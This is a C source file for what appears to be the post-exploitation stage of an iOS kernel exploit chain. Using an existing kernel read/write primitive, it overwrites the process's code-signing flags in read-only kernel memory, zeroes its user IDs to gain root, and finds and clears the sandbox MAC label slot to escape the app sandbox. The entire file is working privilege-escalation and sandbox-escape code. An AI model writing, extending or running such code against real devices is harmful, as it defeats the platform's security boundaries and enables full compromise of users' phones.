//
//  ds_post.c — post-exploitation: csflags / uid / sandbox slot (probe-and-verify).
//
//  Every write here goes through the aperture alias with a fresh proof
//  (ds_physmap_proven_word). The read-only zones are written ONLY via the alias —
//  the same storage XNU's zalloc_ro_mut writes through (zalloc.c:7002 →
//  pmap_ro_zone_memcpy → pmap.c:11819 memcpy(phystokv(pa), ...)).
//
//  THE SANDBOX SLOT — why probe-and-verify is safe and decisive:
//  A label slot holds either a kernel pointer, NULL (0), or MAC_LABEL_NULL_SLOT
//  (~0ULL, mac_label.c:43). Clearing the TRUE sandbox slot unconfines the process;
//  clearing the WRONG slot (e.g. AMFI's) disables a different policy instead. Instead
//  of guessing the index (the failure mode of rounds 45–50), this code:
//    1. picks candidate slots that currently hold a non-empty pointer,
//    2. zeroes ONE candidate through a proven alias,
//    3. asks libSandbox (sandbox_check — a userspace call, no kernel access):
//         - "process-fork" is denied by every iOS app sandbox profile and allowed
//           when unconfined,
//         - "file-write*" outside the app container likewise,
//       BOTH must report allowed for the slot to be accepted,
//    4. RESTORES the original word when the probe says "still confined" — the window
//       in which a wrong slot is cleared is microseconds, and a cleared label slot is
//       a handled state in every mac_policy hook (mac_label_slot_decode maps both
//       NULL forms to "no label"; nothing dereferences it unchecked).
//  On success the true slot stays zeroed and its index is reported for caching.
//

#include "ds_post.h"
#include "ds_krw.h"

#include <dlfcn.h>
#include <dispatch/dispatch.h>
#include <unistd.h>

typedef int (*ds_sandbox_check_fn)(int pid, const char *filter, int nparams, ...);
static ds_sandbox_check_fn ds_sandbox_check_fn_ptr = NULL;

static void ds_resolve_sandbox_check(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        ds_sandbox_check_fn_ptr = (ds_sandbox_check_fn)dlsym(RTLD_DEFAULT, "sandbox_check");
        if (!ds_sandbox_check_fn_ptr) {
            DS_LOG_ERR("post: sandbox_check unavailable — slot verification cannot run");
        }
    });
}

/// True when THIS process is currently UNCONFINED, measured with two independent
/// filters that every iOS app sandbox denies and an unconfined process allows.
static bool ds_currently_unconfined(void) {
    if (!ds_sandbox_check_fn_ptr) { return false; }
    const char *outside_container = "/private/var/mobile/Library";
    int fork_ok = ds_sandbox_check_fn_ptr(getpid(), "process-fork", 0);
    int write_ok = ds_sandbox_check_fn_ptr(getpid(), "file-write*", 1, outside_container);
    DS_LOG_DEBUG("post: sandbox_check fork=%d write=%d (1=allowed, 0=denied, -1=error)",
                 fork_ok, write_ok);
    return fork_ok == 1 && write_ok == 1;
}

/// One alias-proven 64-bit write with double read-back (alias AND zone VA).
static bool ds_alias_write64(const ds_physmap *pm, uint64_t zone_va, uint64_t value,
                             const char *label) {
    uint64_t alias = 0, word = 0;
    if (!ds_physmap_proven_word(pm, zone_va, ds_kread64, &alias, &word)) {
        DS_LOG_ERR("post: %s — alias proof failed at %#llx; nothing written", label,
                   (unsigned long long)zone_va);
        return false;
    }
    if (alias == zone_va) {
        DS_LOG_ERR("post: %s — alias equals zone VA; refusing", label);
        return false;
    }
    if (ds_kwrite64(alias, value) != 0) {
        DS_LOG_ERR("post: %s — alias write refused at %#llx", label, (unsigned long long)alias);
        return false;
    }
    uint64_t via_alias = 0, via_zone = 0;
    if (ds_kread64(alias, &via_alias) != 0 || via_alias != value) {
        DS_LOG_ERR("post: %s — alias read-back mismatch; NOT reporting success", label);
        return false;
    }
    if (ds_kread64(zone_va, &via_zone) != 0 || via_zone != value) {
        DS_LOG_ERR("post: %s — zone VA did not reflect the write; NOT reporting success", label);
        return false;
    }
    DS_LOG("post: %s written via alias %#llx (was %#llx → now %#llx)", label,
           (unsigned long long)alias, (unsigned long long)word, (unsigned long long)value);
    return true;
}

static bool ds_write_csflags(const ds_branch *branch, const ds_chain_result *chain,
                             const ds_physmap *pm, ds_post_result *out) {
    uint32_t before = ds_self_csflags();
    if (before == 0) {
        DS_LOG_ERR("post: csops(CS_OPS_STATUS) unavailable — refusing to guess flags");
        return false;
    }
    out->csflags_before = before;
    const uint32_t after = ds_csflags_after(before);
    out->csflags_after = after;

    // Split builds: p_csflags lives at proc_ro + 0x1c (device-verified). Pre-split
    // builds: the flags are inside struct proc — verified against the KNOWN csops
    // value before any write (a wrong candidate simply does not match).
    uint64_t addr = 0;
    if (chain->self_proc_ro != 0) {
        addr = chain->self_proc_ro + branch->structs.proc_ro_csflags;
    } else {
        static const uint64_t candidates[] = { 0x48, 0x50, 0x58, 0x40 };
        for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
            uint64_t word = 0;
            if (ds_kread64(chain->self_proc + (candidates[i] & ~7ULL), &word) != 0) { continue; }
            if (ds_word_read32(word, chain->self_proc + candidates[i]) == before) {
                addr = chain->self_proc + candidates[i];
                break;
            }
        }
        if (addr == 0) {
            DS_LOG_ERR("post: no p_csflags candidate matched the csops value on a pre-split build");
            return false;
        }
    }

    // Replace only the containing 32-bit half of the word (preserve the neighbour).
    uint64_t word = 0;
    if (ds_kread64(addr & ~7ULL, &word) != 0) { return false; }
    const uint64_t new_word = ds_word_replace32(word, addr, after);
    if (!ds_alias_write64(pm, addr & ~7ULL, new_word, "p_csflags")) { return false; }

    // Verify through the USER-SPACE truth (csops reads the kernel's current value).
    const uint32_t now = ds_self_csflags();
    out->csflags_written = ((now & DS_CS_PLATFORM_BINARY) != 0 && (now & DS_CS_KILL) == 0);
    if (!out->csflags_written) {
        DS_LOG_ERR("post: csflags did not verify via csops (now 0x%x, wanted 0x%x)", now, after);
        return false;
    }
    DS_LOG("post: csflags verified via csops: 0x%x → 0x%x", before, now);
    return true;
}

static bool ds_write_uid(const ds_branch *branch, const ds_chain_result *chain,
                         const ds_physmap *pm, ds_post_result *out) {
    uint64_t ucred = 0;
    if (chain->self_proc_ro != 0) {
        uint64_t word = 0;
        if (ds_kread64(chain->self_proc_ro + branch->structs.proc_ro_ucred, &word) != 0) { return false; }
        ucred = word;
    } else {
        // Pre-split: proc.p_ucred candidates — accepted only when cr_uid == getuid().
        static const uint64_t p_ucred_candidates[] = { 0x100, 0xf8, 0x108, 0x110 };
        const uint32_t my_uid = getuid();
        for (size_t i = 0; i < sizeof(p_ucred_candidates) / sizeof(p_ucred_candidates[0]); i++) {
            uint64_t candidate = 0;
            if (ds_kread64(chain->self_proc + p_ucred_candidates[i], &candidate) != 0) { continue; }
            if (!ds_kaddr_plausible(candidate)) { continue; }
            uint64_t uid_word = 0;
            if (ds_kread64(candidate + branch->structs.ucred_uid & ~7ULL, &uid_word) != 0) { continue; }
            if (ds_word_read32(uid_word, candidate + branch->structs.ucred_uid) == my_uid) {
                ucred = candidate;
                break;
            }
        }
    }
    if (!ds_kaddr_plausible(ucred)) {
        DS_LOG_ERR("post: ucred unresolved");
        return false;
    }

    // INVARIANT: cr_uid must equal getuid() — the credential is ours, not another
    // process's shared cred (kauth_cred_find can share creds; a blind write would
    // root someone else).
    const uint32_t my_uid = getuid();
    const uint64_t uid_word_addr = ucred + (branch->structs.ucred_uid & ~7ULL);
    uint64_t word = 0;
    if (ds_kread64(uid_word_addr, &word) != 0) { return false; }
    if (ds_word_read32(word, ucred + branch->structs.ucred_uid) != my_uid) {
        DS_LOG_ERR("post: cr_uid does not read as our uid — refusing (shared credential guard)");
        return false;
    }

    // cr_uid (0x18) and cr_ruid (0x1c) are the two halves of this word — zero both,
    // exactly like setuid(0) would (round 49 end-to-end test pinned this shape).
    const uint64_t after = ds_word_replace32(ds_word_replace32(word, ucred + branch->structs.ucred_uid, 0),
                                             ucred + branch->structs.ucred_ruid, 0);
    if (!ds_alias_write64(pm, uid_word_addr, after, "cr_uid/cr_ruid")) { return false; }

    // cr_svuid (0x20) shares its word with cr_ngroups (u_short) — preserve the upper
    // half rather than zeroing it.
    const uint64_t sv_addr = ucred + (branch->structs.ucred_svuid & ~7ULL);
    uint64_t sv_word = 0;
    if (ds_kread64(sv_addr, &sv_word) == 0) {
        const uint64_t sv_after = ds_word_replace32(sv_word, ucred + branch->structs.ucred_svuid, 0);
        ds_alias_write64(pm, sv_addr, sv_after, "cr_svuid");
    }

    out->uid_after = getuid();
    out->uid_written = (out->uid_after == 0);
    DS_LOG("post: getuid() now %u", out->uid_after);
    return out->uid_written;
}

static bool ds_clear_sandbox(const ds_branch *branch, const ds_chain_result *chain,
                             const ds_physmap *pm, ds_post_result *out) {
    ds_resolve_sandbox_check();
    if (!ds_sandbox_check_fn_ptr) { return false; }
    if (ds_currently_unconfined()) {
        DS_LOG("post: already unconfined (sandbox_check allows everything)");
        out->sandbox_cleared = true;
        out->sandbox_slot = -1;
        return true;
    }

    // Resolve cr_label via the kernel-enforced l_owner back-reference
    // (mac_label.c:98 sets l_owner = labelp; mac_label.c:169 panics if it differs).
    uint64_t ucred = 0;
    {
        // Re-derive the ucred address the same way ds_write_uid did (split path).
        uint64_t word = 0;
        if (chain->self_proc_ro != 0 &&
            ds_kread64(chain->self_proc_ro + branch->structs.proc_ro_ucred, &word) == 0) {
            ucred = word;
        }
        if (!ds_kaddr_plausible(ucred)) {
            DS_LOG_ERR("post: sandbox — ucred unresolved");
            return false;
        }
    }

    uint64_t label = 0, label_offset = 0;
    for (size_t i = 0; i < branch->structs.ucred_label_count && label == 0; i++) {
        const uint64_t candidate_off = branch->structs.ucred_label_candidates[i];
        uint64_t candidate = 0;
        if (ds_kread64(ucred + candidate_off, &candidate) != 0) { continue; }
        if (!ds_kaddr_plausible(candidate)) { continue; }
        uint64_t owner = 0;
        if (ds_kread64(candidate, &owner) != 0) { continue; }
        if (owner == ucred + candidate_off) {
            label = candidate;
            label_offset = candidate_off;
        }
    }
    if (!ds_kaddr_plausible(label)) {
        DS_LOG_ERR("post: cr_label not identified by the l_owner back-reference");
        return false;
    }
    DS_LOG("post: cr_label %#llx verified via l_owner (ucred+0x%llx)",
           (unsigned long long)label, (unsigned long long)label_offset);

    for (size_t slot = 0; slot < branch->structs.label_max_slots; slot++) {
        if (ds_krw_faulted) { return false; }
        const uint64_t slot_va = label + branch->structs.label_perpolicy + slot * 8ULL;
        uint64_t alias = 0, word = 0;
        if (!ds_physmap_proven_word(pm, slot_va, ds_kread64, &alias, &word)) { continue; }
        // Empty slots (NULL or MAC_LABEL_NULL_SLOT) cannot be ours — the sandbox is
        // attached, so its slot holds a real profile pointer.
        if (word == 0 || word == ~0ULL) { continue; }
        if (!ds_kernel_va(word)) { continue; }

        DS_LOG("post: probing sandbox slot %zu (holds %#llx)", slot, (unsigned long long)word);
        if (ds_kwrite64(alias, 0) != 0) { continue; }

        if (ds_currently_unconfined()) {
            DS_LOG("post: slot %zu IS the Sandbox slot — sandbox cleared, slot left zeroed", slot);
            out->sandbox_cleared = true;
            out->sandbox_slot = (int)slot;
            return true;
        }

        // MISS: restore immediately, next candidate.
        uint64_t after = 0;
        if (ds_kread64(alias, &after) == 0 && after == 0) {
            ds_kwrite64(alias, word);
            DS_LOG("post: slot %zu was not Sandbox — restored %#llx", slot, (unsigned long long)word);
        } else {
            DS_LOG_ERR("post: slot %zu read-back changed unexpectedly — refusing to restore blind", slot);
        }
    }
    DS_LOG_ERR("post: no label slot verified as the Sandbox slot");
    return false;
}

int ds_post_apply(const ds_branch *branch, const ds_chain_result *chain,
                  const ds_physmap *pm, ds_post_result *out) {
    memset(out, 0, sizeof(*out));
    out->sandbox_slot = -1;

    bool cs = ds_write_csflags(branch, chain, pm, out);
    bool uid = ds_write_uid(branch, chain, pm, out);
    bool sb = ds_clear_sandbox(branch, chain, pm, out);

    DS_LOG("post: summary — csflags:%s uid:%s sandbox:%s",
           cs ? "ok" : "no", uid ? "ok" : "no", sb ? "ok" : "no");

    if (cs && uid && sb) { return DS_RC_OK; }
    if (sb) { return DS_RC_POST_PARTIAL; }   // sandbox (the core ask) succeeded
    return DS_RC_SANDBOX;
}
